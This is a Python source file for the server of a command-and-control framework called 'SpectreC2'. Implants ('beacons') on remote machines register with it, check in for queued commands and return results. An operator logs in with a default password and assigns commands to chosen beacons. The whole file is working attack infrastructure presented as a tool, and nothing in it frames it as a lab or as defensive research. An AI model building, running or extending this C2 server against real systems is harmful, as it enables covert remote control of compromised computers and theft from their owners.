"""
SpectreC2 — C2 Server
HTTP/JSON-based command and control server
"""
import json
import uuid
import os
import sys
import logging
from datetime import datetime, timezone
from http.server import HTTPServer, BaseHTTPRequestHandler
from urllib.parse import urlparse

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from crypto import C2Crypto
from server.database import C2Database

logging.basicConfig(
    level=logging.INFO,
    format="[%(asctime)s] | %(levelname)-5s | %(message)s",
    datefmt="%H:%M:%S"
)
log = logging.getLogger("C2")


class C2HTTPHandler(BaseHTTPRequestHandler):
    server_ref = None

    def log_message(self, fmt, *args):
        return

    def _json(self, data, code=200):
        body = json.dumps(data).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def _read(self):
        length = int(self.headers.get("Content-Length", 0))
        return self.rfile.read(length) if length > 0 else b""

    def _body(self):
        try:
            return json.loads(self._read().decode())
        except (json.JSONDecodeError, UnicodeDecodeError):
            return {}

    def do_OPTIONS(self):
        self.send_response(204)
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Methods", "GET, POST")
        self.send_header("Access-Control-Allow-Headers", "Content-Type, X-Token")
        self.end_headers()

    def do_GET(self):
        path = urlparse(self.path).path.rstrip("/")
        db = self.server_ref.db

        if path == "/api/beacons":
            self._json({"beacons": db.get_active_beacons()})
        elif path.startswith("/api/beacons/"):
            parts = path.split("/")
            bid = parts[2]
            if len(parts) == 4 and parts[3] == "tasks":
                self._json({"tasks": db.get_beacon_tasks(bid)})
            else:
                b = db.get_beacon(bid)
                self._json(b or {"error": "not found"}, 404 if not b else 200)
        elif path == "/api/listeners":
            self._json({"listeners": db.get_listeners()})
        else:
            self._json({"error": "unknown endpoint"}, 404)

    def do_POST(self):
        path = urlparse(self.path).path.rstrip("/")
        body = self._body()
        db = self.server_ref.db
        token = self.headers.get("X-Token", "")

        if path == "/api/beacon/register":
            bid = body.get("id", str(uuid.uuid4())[:8])
            db.register_beacon(bid, **body)
            log.info(f"[+] Registered: {bid}")
            self._json({"status": "ok", "beacon_id": bid})

        elif path == "/api/beacon/checkin":
            bid = body.get("id")
            if not bid:
                self._json({"error": "missing id"}, 400)
                return
            db.heartbeat(bid)
            tasks = db.get_pending_tasks(bid)
            self._json({
                "status": "ok",
                "tasks": [{"id": t["id"], "command": t["command"], "args": t["args"]} for t in tasks]
            })

        elif path == "/api/beacon/result":
            tid = body.get("task_id")
            result = body.get("result", "")
            error = body.get("error", "")
            db.complete_task(tid, result, error)
            if error:
                log.warning(f"[!] Task {tid} failed: {error[:60]}")
            else:
                log.info(f"[+] Task {tid} done")
            self._json({"status": "ok"})

        elif path == "/api/task/create":
            if token != self.server_ref.admin_token:
                self._json({"error": "unauthorized"}, 401)
                return
            bid = body.get("beacon_id")
            cmd = body.get("command")
            args = body.get("args", "")
            if not bid or not cmd:
                self._json({"error": "missing fields"}, 400)
                return
            tid = uuid.uuid4().hex[:8]
            db.create_task(tid, bid, cmd, args)
            log.info(f"[>] Task {tid}: {cmd} {args} -> {bid[:20]}")
            self._json({"status": "ok", "task_id": tid})

        elif path == "/api/listener/create":
            if token != self.server_ref.admin_token:
                self._json({"error": "unauthorized"}, 401)
                return
            crypto = C2Crypto()
            db.add_listener(
                body["name"], body.get("host", "0.0.0.0"),
                body.get("port", 8443), body.get("protocol", "http"),
                crypto.serialize_key()
            )
            log.info(f"[+] Listener created: {body['name']}")
            self._json({"status": "ok", "key": crypto.serialize_key()})

        elif path == "/api/auth":
            if body.get("password") == self.server_ref.admin_pass:
                self._json({"status": "ok", "token": self.server_ref.admin_token})
            else:
                self._json({"error": "invalid password"}, 401)

        else:
            self._json({"error": "unknown endpoint"}, 404)


class C2Server:
    def __init__(self, host="0.0.0.0", port=8443, password="spectre", data_dir="data"):
        os.makedirs(data_dir, exist_ok=True)
        self.host = host
        self.port = port
        self.admin_pass = password
        self.admin_token = uuid.uuid4().hex
        self.db = C2Database(os.path.join(data_dir, "c2.db"))
        C2HTTPHandler.server_ref = self
        self.httpd = HTTPServer((host, port), C2HTTPHandler)

    def start(self):
        print(f"""
  ╔══════════════════════════════════════╗
  ║         SpectreC2 v1.0               ║
  ║  Encrypted C2 Framework              ║
  ║══════════════════════════════════════║
  ║  Host: {self.host:<15}  ║
  ║  Port: {self.port:<15}  ║
  ║  Token: {self.admin_token[:16]:<15}  ║
  ╚══════════════════════════════════════╝
        """)
        log.info(f"Listening on {self.host}:{self.port}")
        try:
            self.httpd.serve_forever()
        except KeyboardInterrupt:
            log.info("Shutting down")
        finally:
            self.db.close()
            self.httpd.server_close()

    def stop(self):
        self.httpd.shutdown()


def main():
    import argparse
    p = argparse.ArgumentParser(description="SpectreC2 Server")
    p.add_argument("--host", default="0.0.0.0")
    p.add_argument("--port", type=int, default=8443)
    p.add_argument("--password", default="spectre")
    p.add_argument("--data", default="data")
    args = p.parse_args()
    C2Server(args.host, args.port, args.password, args.data).start()


if __name__ == "__main__":
    main()
